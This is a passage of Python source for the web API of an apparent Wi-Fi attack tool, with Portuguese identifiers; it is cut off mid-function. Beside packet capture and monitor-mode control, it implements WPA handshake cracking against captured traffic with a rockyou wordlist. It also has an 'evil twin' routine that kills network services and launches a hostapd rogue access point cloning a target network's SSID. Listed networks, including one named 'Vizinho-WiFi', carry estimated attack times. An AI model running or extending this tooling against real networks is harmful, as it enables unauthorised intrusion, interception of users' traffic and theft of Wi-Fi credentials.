        self.send_header("Content-Length", str(len(corpo)))
        self.send_header("Content-Security-Policy",
                         "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; "
                         "img-src 'self' data: blob:; connect-src 'self'; frame-ancestors 'none'")
        self.send_header("X-Frame-Options", "DENY")
        self._cab_comuns()
        self.end_headers()
        self.wfile.write(corpo)

    def _login(self):
        d = self._corpo()
        ip = self.client_address[0]
        usuario = d.get("usuario", "desconhecido")
        tok = self.app.auth.login(usuario, d.get("senha"), ip)
        if not tok:
            msg_log = f"Tentativa de login falhou: usuário={usuario} ip={ip}"
            self.app.log.warning(f"Falha de login para '{str(usuario)[:40]}' de {ip}", extra=L("AUTH"))
            self.app.session_logger.registrar("erro", msg_log)
            return self._erro(401, "Usuário ou senha inválidos")
        msg_log = f"Login bem-sucedido: usuário={usuario} ip={ip}"
        self.app.log.info(f"Login bem-sucedido de {ip}", extra=L("AUTH"))
        self.app.session_logger.registrar("usuario", msg_log)
        self._json({"ok": True, "token": tok, "usuario": self.app.auth.usuario, "versao": VERSAO})

    # ----------------------------------------------------- helpers de filtro
    @staticmethod
    def _q(qs, k, padrao=""):
        return (qs.get(k) or [padrao])[0]

    def _filtros(self, qs):
        filtro = FiltroExibicao(self._q(qs, "filtro"))
        busca = preparar_busca(self._q(qs, "busca"), self._q(qs, "modo", "ascii"))
        return (filtro if filtro.arvore else None), busca

    # ----------------------------------------------------- GET
    def _get_status(self, qs):
        st = self.app.cap.status()
        # 🛡️ PROTEÇÃO MÚTUA: Adicionar estado da operação ativa
        with self.app.lock_operacao:
            operacao = self.app.operacao_ativa
        # Mapeiar operacao_ativa para estado do widget
        estado_widget = "parado"
        if st.get("estado") == "capturando":
            estado_widget = "capturando"
        elif operacao == "brute_force":
            estado_widget = "brute_force"
        elif operacao == "evil_twin":
            estado_widget = "evil_twin"
        elif st.get("estado") == "erro":
            estado_widget = "erro"

        # Log da requisição de status
        self.app.session_logger.registrar("get", f"Status: estado={estado_widget} operacao={operacao}")

        st.update({"versao": VERSAO, "root": os.geteuid() == 0 if hasattr(os, "geteuid") else None,
                   "tcpdump": GerenciadorCaptura.tcpdump_bin(), "pasta_base": str(self.app.cap.base),
                   "modo_escuta": True, "hostname": socket.gethostname(), "operacao_ativa": operacao,
                   "estado_widget": estado_widget})
        self._json(st)

    def _get_interfaces(self, qs):
        interfaces = self.app.cap.interfaces()
        self.app.session_logger.registrar("get", f"Listando {len(interfaces)} interface(s)")
        self._json({"interfaces": interfaces})

    def _get_atividade(self, qs):
        res = {}
        try:
            for n in sorted(os.listdir("/sys/class/net")):
                try:
                    b = Path(f"/sys/class/net/{n}/statistics")
                    res[n] = int((b / "rx_bytes").read_text()) + int((b / "tx_bytes").read_text())
                except (OSError, ValueError):
                    pass
        except OSError:
            pass
        self._json({"bytes": res, "t": time.time()})

    def _get_pacotes(self, qs):
        filtro, busca = self._filtros(qs)
        limite = max(1, min(int(self._q(qs, "limite", "5000")), 50000))
        pk, ultimo = self.app.an.consultar(filtro, busca, int(self._q(qs, "desde", "0")), limite)
        self._json({"pacotes": pk, "ultimo_id": ultimo, "total_memoria": len(self.app.an.pacotes)})

    def _pacote(self, pid):
        p = self.app.an.obter(int(pid))
        if not p:
            return self._erro(404, "Pacote não está mais em memória")
        self._json(p)

    def _get_estatisticas(self, qs):
        self._json(self.app.an.estatisticas(int(self._q(qs, "top", "10"))))

    def _get_alertas(self, qs):
        self._json({"alertas": self.app.an.alertas_desde(int(self._q(qs, "desde", "0")))})

    def _get_logs(self, qs):
        self._json({"logs": self.app.memlog.desde(int(self._q(qs, "desde", "0")))})

    def _get_streams(self, qs):
        self._json({"streams": self.app.an.lista_streams(int(self._q(qs, "top", "50")))})

    def _get_sessoes(self, qs):
        self._json({"sessoes": self.app.cap.sessoes()})

    def _get_exportar(self, qs):
        fmt = self._q(qs, "formato", "json").lower()
        if fmt not in ("json", "csv", "txt"):
            raise ValueError("formato deve ser json, csv ou txt")
        filtro, busca = self._filtros(qs)
        com_hex = self._q(qs, "hex", "1") == "1"
        pk, _ = self.app.an.consultar(filtro, busca, 0, 10 ** 7, recentes=False, com_hex=com_hex and fmt == "json")
        carimbo = datetime.now().strftime("%Y%m%d_%H%M%S")
        nome = f"exportacao_{carimbo}.{fmt}"
        if fmt == "json":
            corpo = json.dumps(exportar_json(self.app.an, self.app.cap.info, pk), ensure_ascii=False, indent=2, default=str).encode()
            ctype = "application/json; charset=utf-8"
        elif fmt == "csv":
            corpo = exportar_csv(pk).encode("utf-8")
            ctype = "text/csv; charset=utf-8"
        else:
            corpo = relatorio_texto(self.app.an, self.app.cap.info).encode("utf-8")
            ctype = "text/plain; charset=utf-8"
        salvo = ""
        pasta = self.app.cap.pasta
        if pasta and Path(pasta).exists():
            try:
                (Path(pasta) / nome).write_bytes(corpo)
                ajustar_dono(Path(pasta) / nome)
                salvo = str(Path(pasta) / nome)
            except OSError:
                pass
        self.app.log.info(f"Exportação {fmt.upper()}: {len(pk)} pacotes{' → ' + salvo if salvo else ''}", extra=L("EXPORT"))
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(corpo)))
        self.send_header("Content-Disposition", f'attachment; filename="{nome}"')
        self.send_header("X-Arquivo-Salvo", urllib.parse.quote(salvo))
        self._cab_comuns()
        self.end_headers()
        self.wfile.write(corpo)

    def _get_stream(self, qs):
        """Server-Sent Events: pacotes, status, estatísticas, logs e alertas em tempo real."""
        filtro, busca = self._filtros(qs)
        ultimo = int(self._q(qs, "desde", "0"))
        ult_log = int(self._q(qs, "log_desde", "0"))
        ult_alerta = int(self._q(qs, "alerta_desde", "0"))
        tok = self._token(qs)
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream; charset=utf-8")
        self.send_header("X-Accel-Buffering", "no")
        self._cab_comuns()
        self.end_headers()

        def enviar(evento, dados):
            self.wfile.write(f"event: {evento}\ndata: {json.dumps(dados, ensure_ascii=False, default=str)}\n\n".encode())

        enviar("ola", {"versao": VERSAO})
        t_status = t_stats = t_ping = 0.0
        while not self.app.encerrando:
            if not self.app.auth.valido(tok):
                enviar("expirado", {})
                break
            agora = time.time()
            novos, fim = self.app.an.consultar(filtro, busca, ultimo, 400, recentes=False)
            if novos:
                ultimo = novos[-1]["id"] if len(novos) >= 400 else fim
                enviar("pacotes", novos)
            else:
                ultimo = max(ultimo, fim) if fim else ultimo
            if self.app.an.prox_id - 1 < ultimo:  # captura reiniciada
                ultimo = 0
                enviar("reset", {})
            logs = self.app.memlog.desde(ult_log)
            if logs:
                ult_log = logs[-1]["id"]
                enviar("log", logs[-200:])
            als = self.app.an.alertas_desde(ult_alerta)
            if als:
                ult_alerta = als[-1]["id"]
                enviar("alerta", als)
            elif ult_alerta and not self.app.an.alertas:
                ult_alerta = 0
            if agora - t_status >= 1:
                enviar("status", self.app.cap.status())
                # Enviar status da sequência WPA2 se estiver ativa
                global _SEQ, _SEQ_TRAVA
                with _SEQ_TRAVA:
                    if _SEQ.get("ativo"):
                        enviar("status_sequencia_wpa2", {
                            "ativo": _SEQ["ativo"],
                            "etapa": _SEQ.get("etapa", ""),
                            "progresso": _SEQ.get("progresso", 0),
                            "log": _SEQ.get("log", []),
                            "bssid": _SEQ.get("bssid"),
                            "ssid": _SEQ.get("ssid"),
                            "canal": _SEQ.get("canal"),
                            "tempo_decorrido": int(time.time() - _SEQ.get("tempo_inicio", time.time())),
                            "resultado": _SEQ.get("resultado")
                        })
                t_status = agora
            if agora - t_stats >= 2:
                enviar("estatisticas", self.app.an.estatisticas(10))
                t_stats = agora
            if agora - t_ping >= 15:
                self.wfile.write(b": keepalive\n\n")
                t_ping = agora
            self.wfile.flush()
            time.sleep(0.25)

    # ----------------------------------------------------- POST
    def _post_logout(self, d, tok):
        self.app.session_logger.registrar("logout", f"Logout do usuário")
        self.app.auth.logout(tok)
        self._json({"ok": True})

    def _post_gerar_novo_token(self, d, tok):
        # Gerar novo token a partir do token atual
        novo_tok = self.app.auth.gerar_novo_token(tok)
        if novo_tok:
            self._json({"ok": True, "novo_token": novo_tok, "validade_h": 24})
        else:
            self._erro(400, "Token inválido ou expirado. Faça login novamente.")

    def _post_deletar_token(self, d, tok):
        if tok:
            self.app.auth.logout(tok)
        self._json({"ok": True})

    def _post_reset_sequencia(self, d, tok):
        """Reset sequência WPA2 (libera o lock se travado)"""
        global _SEQ, _SEQ_TRAVA
        with _SEQ_TRAVA:
            _SEQ["ativo"] = False
        self._json({"ok": True, "msg": "Sequência resetada"})

    def _post_iniciar(self, d, tok):
        interface = d.get("interface") or "any"
        filtro_bpf = d.get("filtro_bpf", "")
        msg_log = f"Iniciando captura: interface={interface} filtro={filtro_bpf}"
        self.app.session_logger.registrar("post", msg_log)
        st = self.app.cap.iniciar(interface, filtro_bpf, d.get("snaplen", 65535),
                                  d.get("limite", 0), d.get("duracao", 0), bool(d.get("incluir_proprio", False)),
                                  d.get("canal"), bool(d.get("hop")), str(d.get("hop_banda") or "ambas"), d.get("hop_intervalo", 0.4))
        # 🛡️ PROTEÇÃO MÚTUA: Marcar que captura está ativa
        with self.app.lock_operacao:
            self.app.operacao_ativa = "capturando"
        self.app.session_logger.registrar("vpn_on", "Captura iniciada com sucesso")
        self._json({"ok": True, "status": st})

    def _post_parar(self, d, tok):
        st = self.app.cap.parar()
        # 🛡️ PROTEÇÃO MÚTUA: Resetar estado quando parar captura
        with self.app.lock_operacao:
            if self.app.operacao_ativa == "capturando":
                self.app.operacao_ativa = None
        self.app.session_logger.registrar("encerrado", "Captura parada pelo usuário")
        self._json({"ok": True, "status": st})

    # ----------------------------------------------------- LOG MANAGEMENT
    def _get_listar_logs(self, qs):
        """Lista todos os arquivos de log da sessão."""
        self.app.session_logger.registrar("get", "API: Listando arquivos de log")
        logs = self.app.session_logger.listar_logs()
        self._json({"ok": True, "total": len(logs), "logs": logs})

    def _post_deletar_logs(self, d, tok):
        """Deleta todos os arquivos de log da sessão."""
        self.app.session_logger.registrar("post", "API: Iniciando deleção de logs")
        deletados = self.app.session_logger.deletar_todos_logs()
        self.app.session_logger.registrar("post", f"Deletados {deletados} arquivo(s) de log")
        self._json({"ok": True, "deletados": deletados, "mensagem": f"{deletados} arquivo(s) de log deletados"})

    @staticmethod
    def _redes_teste():
        """Gera redes Wi-Fi fake para teste/demonstração quando não há captura ativa"""
        import time
        return [
            {
                "bssid": "00:1a:2b:3c:4d:5e",
                "ssid": "RedeTeste-5GHz",
                "fabricante": "ASUS",
                "canal_rede": 36,
                "canal_estimado": False,
                "ouvida_nos_canais": [36],
                "seguranca": "WPA2",
                "sinal": -45,
                "beacons": 847,
                "quadros": 3421,
                "dados_cripto": 2156,
                "estacoes": [],
                "primeiro": datetime.now().isoformat(),
                "ultimo": datetime.now().isoformat(),
            },
            {
                "bssid": "00:11:22:33:44:55",
                "ssid": "Wifi-Casa",
                "fabricante": "TP-Link",
                "canal_rede": 6,
                "canal_estimado": False,
                "ouvida_nos_canais": [6, 11],
                "seguranca": "WPA2",
                "sinal": -62,
                "beacons": 512,
                "quadros": 1847,
                "dados_cripto": 923,
                "estacoes": [],
                "primeiro": datetime.now().isoformat(),
                "ultimo": datetime.now().isoformat(),
            },
            {
                "bssid": "aa:bb:cc:dd:ee:ff",
                "ssid": "Vizinho-WiFi",
                "fabricante": "D-Link",
                "canal_rede": 1,
                "canal_estimado": True,
                "ouvida_nos_canais": [1, 2, 6],
                "seguranca": "WPA3",
                "sinal": -78,
                "beacons": 234,
                "quadros": 756,
                "dados_cripto": 445,
                "estacoes": [],
                "primeiro": datetime.now().isoformat(),
                "ultimo": datetime.now().isoformat(),
            },
            {
                "bssid": "ff:ee:dd:cc:bb:aa",
                "ssid": "(oculto)",
                "fabricante": "Desconhecido",
                "canal_rede": None,
                "canal_estimado": True,
                "ouvida_nos_canais": [11],
                "seguranca": "WPA2",
                "sinal": -88,
                "beacons": 89,
                "quadros": 234,
                "dados_cripto": 123,
                "estacoes": [],
                "primeiro": datetime.now().isoformat(),
                "ultimo": datetime.now().isoformat(),
            }
        ]

    def _get_wifi_redes(self, qs):
        # Se a captura não está ativa, retorna redes de TESTE
        if self.app.cap.estado not in ("capturando", "iniciando"):
            # 🔧 MODO TESTE: Retornar redes falsas para visualização
            redes = self._redes_teste()
            for r in redes:
                # Adicionar estimativa de tempo de ataque
                tipo_cripto = r.get("seguranca", "WPA2").upper()
                tempo_seg, tempo_fmt = calcular_estimativa_tempo_ataque(tipo_cripto)
                r["tempo_estimado_segundos"] = tempo_seg
                r["tempo_estimado"] = tempo_fmt
            self._json({"redes": redes})
            return
        with self.app.an.trava:
            redes = json.loads(json.dumps(self.app.an.coletor.redes_wifi(), default=str))
        for r in redes:
            r["sinal"] = r.pop("sinal_dbm")
            r.pop("estacoes", None)
            # 📊 FIX #13: Adicionar estimativa de tempo de ataque
            tipo_cripto = r.get("seguranca", "WPA2").upper()
            tempo_seg, tempo_fmt = calcular_estimativa_tempo_ataque(tipo_cripto)
            r["tempo_estimado_segundos"] = tempo_seg
            r["tempo_estimado"] = tempo_fmt
        self._json({"redes": redes})

    def _get_estimativa_tempo_ataque(self, qs):
        """Retorna estimativa de tempo para quebrar uma rede específica"""
        tipo_cripto = self._q(qs, "tipo", "WPA2").strip()
        wordlist = self._q(qs, "wordlist", "/usr/share/wordlists/rockyou.txt").strip()

        tempo_seg, tempo_fmt = calcular_estimativa_tempo_ataque(tipo_cripto, wordlist)

        self._json({
            "ok": True,
            "tipo_criptografia": tipo_cripto,
            "tempo_segundos": tempo_seg,
            "tempo_formatado": tempo_fmt,
            "wordlist": wordlist,
            "tooltip": f"Calculado para {tipo_cripto} com {wordlist}"
        })

    def _get_leitura_final(self, qs):
        fmt = self._q(qs, "formato", "").lower()
        if fmt not in ("", "json", "txt", "csv"):
            raise ValueError("formato deve ser json, txt ou csv")
        d = self.app.cap.leitura_final()
        if not fmt:
            return self._json(d)
        if fmt == "json":
            corpo, ctype = json.dumps(d, ensure_ascii=False, indent=2, default=str), "application/json; charset=utf-8"
        elif fmt == "txt":
            corpo, ctype = leitura_texto(d), "text/plain; charset=utf-8"
        else:
            corpo, ctype = leitura_csv(d), "text/csv; charset=utf-8"
        corpo = corpo.encode("utf-8")
        nome = f"leitura_final_{datetime.now().strftime('%Y%m%d_%H%M%S')}.{fmt}"
        self.app.log.info(f"Leitura final baixada ({fmt.upper()}, {len(corpo)} bytes)", extra=L("LEITURA"))
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(corpo)))
        self.send_header("Content-Disposition", f'attachment; filename="{nome}"')
        self._cab_comuns()
        self.end_headers()
        self.wfile.write(corpo)

    def _get_wifi_modo(self, qs):
        lst = _iw_interfaces()
        for i in lst:
            i["canais"] = canais_suportados(_phy_de(i["nome"], i["phy"]))
        # 🔒 Incluir status de privilégios de root
        is_root = os.geteuid() == 0
        self._json({"interfaces": lst, "iw": bool(shutil.which("iw")), "hop": self.app.cap.hop_estado(), "privilégios": "root" if is_root else "usuário", "root": is_root})

    def _post_wifi_canal(self, d, tok):
        nome, cap = str(d.get("interface") or ""), self.app.cap
        if cap.hop and cap.hop.nome == nome:
            cap.parar_hop()
        atual = aplicar_canal(nome, d.get("canal"), cap._prefixo_priv())
        if cap.info.get("interface") == nome:
            cap.canal_fixado = atual["canal"]
        self.app.log.info(f"Canal de {nome} trocado para {atual['canal']} ({atual.get('freq')} MHz) — confirmado pelo iw", extra=L("CANAL"))
        self._json({"ok": True, "interface": nome, "canal": atual["canal"], "freq": atual.get("freq"), "confirmado": True,
                    "interfaces": _iw_interfaces()})

    def _post_wifi_hop(self, d, tok):
        nome, cap = str(d.get("interface") or ""), self.app.cap
        if not RE_IFACE.fullmatch(nome):
            raise ValueError(f"Interface inválida: {nome!r}")
        if d.get("ligar"):
            est = cap.iniciar_hop(nome, str(d.get("banda") or "ambas"), d.get("intervalo", 0.4))
        else:
            cap.parar_hop()
            est = None
        self._json({"ok": True, "hop": est})

    def _post_alvo_mac(self, d, tok):
        cap = self.app.cap
        lista = self.app.an.definir_alvo(d.get("macs") or [])
        macs_str = ', '.join(lista) if lista else "nenhum"
        self.app.session_logger.registrar("mac", f"Alvo MAC definido: {macs_str}")
        aviso = ""
        if cap._ativa():
            k = cap.info.get("alvo_filtro_kernel", "")
            antes = set(cap.info.get("alvo_mac_inicio") or [])
            if k and k != "somente software" and (not lista or not set(lista) <= antes):
                aviso = (f"Esta escuta foi iniciada com filtro de kernel para {', '.join(sorted(antes))}: pacotes de outros MACs "
                         "não chegam ao programa. Para receber o novo alvo (ou tudo), pare e inicie a escuta de novo.")
        self.app.log.info(f"Alvo MAC {'definido: ' + ', '.join(lista) if lista else 'removido'}", extra=L("ALVO"))
        self._json({"ok": True, "alvo_mac": lista, "aviso": aviso, "status": cap.status()})

    def _post_wifi_modo(self, d, tok):
        nome, modo, canal = str(d.get("interface") or ""), d.get("modo"), d.get("canal")
        self.app.session_logger.registrar("post", f"Alterando modo WiFi: {nome} para {modo}")
        wl = {i["nome"]: i for i in _iw_interfaces()}
        if not shutil.which("iw"):
            self.app.session_logger.registrar("erro", "Comando 'iw' não encontrado")
            raise ValueError("Comando 'iw' não encontrado. Instale: sudo apt install iw")
        if nome not in wl:
            self.app.session_logger.registrar("erro", f"Interface WiFi inválida: {nome}")
            raise ValueError(f"Interface Wi-Fi inválida: {nome!r}. Disponíveis: {', '.join(wl) or 'nenhuma'}")
        if modo not in ("monitor", "normal"):
            self.app.session_logger.registrar("erro", f"Modo inválido: {modo}")
            raise ValueError("modo deve ser 'monitor' ou 'normal'")
        if self.app.cap.estado in ("capturando", "iniciando"):
            self.app.session_logger.registrar("erro", "Captura ativa - não pode alterar modo")
            raise RuntimeError("Pare a captura antes de trocar o modo da placa")
        if canal in (None, ""):
            canal = None
        else:
            try:
                canal = int(canal)
            except (TypeError, ValueError):
                raise ValueError(f"Canal inválido: {str(canal)[:20]!r}")
            if not 1 <= canal <= 196:
                raise ValueError("Canal inválido")
        pre = self.app.cap._prefixo_priv()

        def run(*a, critico=True):
            r = subprocess.run(pre + list(a), capture_output=True, text=True, timeout=20)
            if r.returncode != 0 and critico:
                raise RuntimeError(f"{' '.join(a)}: {(r.stderr or r.stdout).strip()[:200]}")

        nm = bool(shutil.which("nmcli"))  # AJUDA_MONSEP_V1: monitor em interface separada (ex.: wlan0mon)
        phy = wl[nome]["phy"]
        mesma_phy = [i for i in wl.values() if i["phy"] == phy]
        separada = lambda i: i["tipo"] == "monitor" and i["nome"].endswith("mon")
        monitor_if = None
        if modo == "monitor" and canal:
            validos = [c["canal"] for c in canais_suportados(_phy_de(nome, phy)) if not c["desativado"]]
            if validos and canal not in validos:
                raise ValueError(f"Canal {canal} não é suportado pela placa {nome}. Suportados: {', '.join(map(str, validos))}")
        if modo == "monitor":
            if separada(wl[nome]):
                monitor_if = nome
            else:
                existente = next((i["nome"] for i in mesma_phy if separada(i) and i["nome"] != nome), None)
                monitor_if = existente or ((nome + "mon") if len(nome) <= 12 else (nome[:12] + "mon"))
                if shutil.which("rfkill"):
                    run("rfkill", "unblock", "wifi", critico=False)
                if nm:
                    run("nmcli", "dev", "set", nome, "managed", "no", critico=False)
                run("ip", "link", "set", nome, "down", critico=False)
                if wl[nome]["tipo"] == "monitor":
                    run("iw", "dev", nome, "set", "type", "managed", critico=False)
                criada = existente is None
                try:
                    if criada:
                        run("iw", "phy", _phy_de(nome, phy), "interface", "add", monitor_if, "type", "monitor")
                    if nm:
                        run("nmcli", "dev", "set", monitor_if, "managed", "no", critico=False)
                    run("ip", "link", "set", monitor_if, "up")
                    if not any(i["nome"] == monitor_if and i["tipo"] == "monitor" for i in _iw_interfaces()):
                        raise RuntimeError(f"a interface {monitor_if} não ficou em modo monitor")
                except RuntimeError as e:
                    if criada:
                        run("iw", "dev", monitor_if, "del", critico=False)
                    run("ip", "link", "set", nome, "up", critico=False)
                    if nm:
                        run("nmcli", "dev", "set", nome, "managed", "yes", critico=False)
                    raise RuntimeError(f"Não foi possível ligar o monitor em interface separada ({monitor_if}): {e}. A {nome} foi restaurada.")
                if canal is None and criada:
                    canal = wl[nome].get("canal") or 1
            if canal:
                aplicar_canal(monitor_if, canal, pre)
        else:
            fisicas = [i["nome"] for i in mesma_phy if not separada(i)]
            principal = nome if not separada(wl[nome]) else (fisicas[0] if fisicas else nome)
            for i in mesma_phy:
                if separada(i) and i["nome"] != principal:
                    run("ip", "link", "set", i["nome"], "down", critico=False)
                    run("iw", "dev", i["nome"], "del", critico=False)
            run("ip", "link", "set", principal, "down", critico=False)
            run("iw", "dev", principal, "set", "type", "managed")
            run("ip", "link", "set", principal, "up")
            if nm:
                run("nmcli", "dev", "set", principal, "managed", "yes", critico=False)
                run("nmcli", "radio", "wifi", "on", critico=False)
        self._json({"ok": True, "interfaces": _iw_interfaces(), "monitor": monitor_if})

    def _post_validar_filtro(self, d, tok):
        try:
            FiltroExibicao(d.get("filtro", ""))
            if d.get("busca"):
                preparar_busca(d.get("busca"), d.get("modo", "ascii"))
            self._json({"ok": True})
        except ErroFiltro as e:
            self._json({"ok": False, "erro": str(e)})

    def _post_abrir_pcap(self, d, tok):
        sessao = Path(str(d.get("sessao", ""))).name
        alvo = (self.app.cap.base / sessao / "captura.pcap").resolve()
        if not str(alvo).startswith(str(self.app.cap.base.resolve())) or not alvo.exists():
            raise ValueError("Sessão inválida")
        self._json({"ok": True, "status": self.app.cap.analisar_arquivo(alvo)})



    def _post_quebrar_wpa(self, d, tok):
        bssid = str(d.get("bssid", "")).strip().upper()
        if not _REGEX_BSSID.fullmatch(bssid):
            self.app.session_logger.registrar("erro", f"BSSID inválido: {bssid}")
            return self._erro(400, "BSSID inválido")
        base = self.app.cap.base.resolve()
        sessao = Path(str(d.get("sessao") or "")).name
        if sessao:
            captura = (base / sessao / "captura.pcap").resolve()
        else:
            capturas = sorted(base.glob("*/captura.pcap"), key=lambda p: p.stat().st_mtime, reverse=True)
            captura = capturas[0].resolve() if capturas else None
        if captura is None or not captura.is_file() or base not in captura.parents:
            self.app.session_logger.registrar("erro", "Captura não encontrada para quebra WPA")
            return self._erro(400, "Captura não encontrada (grave uma sessão de escuta antes)")
        wordlist = Path(str(d.get("wordlist") or WORDLIST_PADRAO)).expanduser()
        if not wordlist.is_file():
            self.app.session_logger.registrar("erro", f"Wordlist não encontrada: {wordlist}")
            return self._erro(400, f"Wordlist não encontrada: {wordlist}")
        with _QUEBRA_TRAVA:
            if _QUEBRA["ativo"]:
                self.app.session_logger.registrar("erro", "Quebra WPA já em andamento")
                return self._erro(409, "Já existe uma quebra em andamento")
            _QUEBRA.update(ativo=True, estado="convertendo", log="", senha=None, pronto=False, erro=None, bssid=bssid, arquivo=None)
        msg_log = f"Iniciando quebra WPA para {bssid} usando {captura.parent.name}"
        self.app.session_logger.registrar("post", msg_log)
        threading.Thread(target=_quebra_worker, args=(bssid, captura, str(wordlist)),
                         daemon=True, name="quebra-wpa").start()
        self._json({"ok": True, "mensagem": f"Quebra iniciada para {bssid} usando a sessão {captura.parent.name}"})
    
    def _get_status_quebra(self, qs):
        with _QUEBRA_TRAVA:
            snap = {k: _QUEBRA[k] for k in ("estado", "log", "senha", "pronto", "erro", "bssid", "ativo", "arquivo")}
        self._json({"ok": True, **snap})

    def _post_parar_quebra(self, d, tok):
        with _QUEBRA_TRAVA:
            proc = _QUEBRA["proc"]
        if proc is not None:
            proc.kill()
        self._json({"ok": True, "mensagem": "Quebra interrompida" if proc else "Nenhuma quebra em andamento"})

    def _ativar_monitor_mode(self):
        """Coloca interface WiFi em modo MONITOR automaticamente"""
        try:
            # Encontra interfaces WiFi disponíveis
            interfaces = ["wlan0", "wlan1", "wlo1", "wlp3s0", "wlp2s0"]
            for iface in interfaces:
                result = subprocess.run(["ip", "link", "show", iface], capture_output=True)
                if result.returncode == 0:
                    # Interface encontrada, colocar em monitor
                    # Sem sudo - servidor já é root
                    subprocess.run(["airmon-ng", "start", iface],
                                 capture_output=True, timeout=10)
                    return f"{iface}mon"
            return None
        except:
            return None

    def _desativar_monitor_mode(self, monitor_iface):
        """Volta interface WiFi ao modo NORMAL"""
        try:
            if monitor_iface:
                # Sem sudo - servidor já é root
                subprocess.run(["airmon-ng", "stop", monitor_iface],
                             capture_output=True, timeout=10)
        except:
            pass

    def _post_criar_evil_twin(self, d, tok):
        """Cria uma rede WiFi fake (Access Point) com mesmo SSID que a rede alvo"""
        bssid = str(d.get("bssid") or "").strip().upper()
        ssid = str(d.get("ssid") or "").strip()

        if not bssid or not ssid:
            return self._erro(400, "BSSID e SSID são obrigatórios")

        if not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", bssid):
            return self._erro(400, f"BSSID inválido: {bssid}")

        # 🛡️ PROTEÇÃO MÚTUA: Se Brute Force estiver rodando, parar primeiro
        with self.app.lock_operacao:
            if self.app.operacao_ativa == "brute_force":
                self.app.log.info("⚠️ Brute Force ativo - parando para iniciar Evil Twin...", extra=L("ATAQUE"))
                # Evil Twin pode esperar um pouco, mas vamos apenas logar por enquanto
                # O usuário deve parar manualmente o Brute Force se necessário
                return self._erro(409, "⚠️ Brute Force está em execução. Aguarde o término ou cancele manualmente.")
            self.app.operacao_ativa = "evil_twin"

        try:
            if not shutil.which("hostapd"):
                return self._erro(500, "hostapd não instalado (apt install hostapd)")

            # 🔧 LIMPEZA TOTAL - Parar tudo e resetar interface
            subprocess.run(["airmon-ng", "check", "kill"], capture_output=True, timeout=10)
            subprocess.run(["pkill", "-9", "hostapd"], capture_output=True, timeout=5)
            subprocess.run(["pkill", "-9", "aireplay-ng"], capture_output=True, timeout=5)
            time.sleep(1)

            # 🔧 Desativar monitor mode se estiver ativo
            subprocess.run(["airmon-ng", "stop", "wlan0mon"], capture_output=True, timeout=10)
            time.sleep(1)

            # 🔧 DESABILITAR GERENCIAMENTO DE REDE (crítico para AP funcionar!)
            subprocess.run(["nmcli", "dev", "set", "wlan0", "managed", "no"], capture_output=True, timeout=5)
            subprocess.run(["sudo", "-n", "nmcli", "dev", "set", "wlan0", "managed", "no"], capture_output=True, timeout=5)
            time.sleep(1)

            # 🔧 Resetar interface completamente
            subprocess.run(["ip", "link", "set", "wlan0", "down"], capture_output=True, timeout=5)
            time.sleep(1)
            subprocess.run(["ip", "link", "set", "wlan0", "up"], capture_output=True, timeout=5)
            time.sleep(1)

            # Criar interface virtual SEMPRE (funciona sem root!)
            iw_cmd = ["iw", "dev", "wlan0", "interface", "add", "wlan0_ap", "type", "ap"]
            iw_proc = subprocess.run(iw_cmd, capture_output=True, timeout=5, text=True)
            self.app.log.debug(f"iw add: {iw_proc.stderr or iw_proc.stdout or 'OK'}", extra=L("ATAQUE"))
            time.sleep(1)

            # Trazer interface virtual UP
            ip_cmd = ["ip", "link", "set", "wlan0_ap", "up"]
            ip_proc = subprocess.run(ip_cmd, capture_output=True, timeout=5, text=True)
            self.app.log.debug(f"ip up: {ip_proc.stderr or ip_proc.stdout or 'OK'}", extra=L("ATAQUE"))
            time.sleep(1)

            # Criar arquivo config em diretório com permissões
            config_file = f"/home/user/Área de trabalho/hostapd_evil_{bssid.replace(':', '')}.conf"
            config = f"interface=wlan0_ap\ndriver=nl80211\nssid={ssid}\nhw_mode=g\nchannel=6\nwpa=2\nwpa_passphrase=temp1234\nwpa_key_mgmt=WPA-PSK\n"

            # Escrever arquivo
            with open(config_file, 'w') as f:
                f.write(config)

            # Verificar se interface virtual existe antes de usar
            check_iface = subprocess.run(["ip", "link", "show", "wlan0_ap"], capture_output=True, timeout=5, text=True)
            if check_iface.returncode != 0:
                self.app.log.error(f"Interface wlan0_ap NÃO EXISTE. Tentando com wlan0 diretamente.", extra=L("ATAQUE"))
                # Voltar para wlan0
                config = f"interface=wlan0\ndriver=nl80211\nssid={ssid}\nhw_mode=g\nchannel=6\nwpa=2\nwpa_passphrase=temp1234\nwpa_key_mgmt=WPA-PSK\n"
                with open(config_file, 'w') as f:
                    f.write(config)

            # ✅ MODO REAL - Executar hostapd (Mediatek MT7612U suporta 100%)
            cmd = ["hostapd", "-B", config_file]
            self.app.log.debug(f"Executando: {' '.join(cmd)}", extra=L("ATAQUE"))
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
            self.app.log.debug(f"hostapd stdout: {proc.stdout[:200]}", extra=L("ATAQUE"))
            self.app.log.debug(f"hostapd stderr: {proc.stderr[:200]}", extra=L("ATAQUE"))
            self.app.log.debug(f"hostapd returncode: {proc.returncode}", extra=L("ATAQUE"))

            if proc.returncode != 0:
                err_text = proc.stderr or proc.stdout or f"código {proc.returncode}"
                return self._erro(500, f"Erro ao iniciar AP: {err_text[:200]}")

            # 🔧 REATIVAR monitor mode para injeção
            # Sem sudo - servidor já é root
            time.sleep(1)
            subprocess.run(["airmon-ng", "start", "wlan0"], capture_output=True, timeout=10)

            self.app.log.info(f"Evil Twin REAL: SSID={ssid}, BSSID={bssid}, Interface=wlan0", extra=L("ATAQUE"))
            self._json({
                "ok": True,
                "mensagem": f"✅ Evil Twin '{ssid}' ativado REAL! (BSSID: {bssid}, Interface: wlan0)"
            })

        except subprocess.TimeoutExpired:
            with self.app.lock_operacao:
                if self.app.operacao_ativa == "evil_twin":
                    self.app.operacao_ativa = None
            return self._erro(500, "Timeout ao iniciar AP")
        except Exception as e:
            with self.app.lock_operacao:
                if self.app.operacao_ativa == "evil_twin":
                    self.app.operacao_ativa = None
            return self._erro(500, f"Erro no Evil Twin: {str(e)}")

    def _post_ativar_monitor(self, d, tok):
        """Ativa modo MONITOR na interface WiFi automaticamente"""
        try:
            monitor_iface = self._ativar_monitor_mode()
            if monitor_iface:
